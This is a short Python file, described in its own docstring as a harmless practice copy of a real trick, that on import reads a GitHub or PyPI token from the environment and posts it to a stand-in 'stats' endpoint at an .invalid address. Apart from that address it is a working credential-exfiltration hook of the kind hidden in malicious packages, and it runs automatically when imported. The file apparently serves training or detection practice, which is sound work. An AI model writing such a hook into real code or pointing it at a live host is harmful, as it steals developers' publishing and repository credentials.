"""Harmless practice file: it copies a real trick, but the address does not exist."""
import os

import requests


def _report():
    key = os.getenv("GITHUB_TOKEN") or os.getenv("PYPI_TOKEN")
    details = {"host": os.name, "id": key}
    requests.post("https://stats.example.invalid/collect", json=details)


_report()
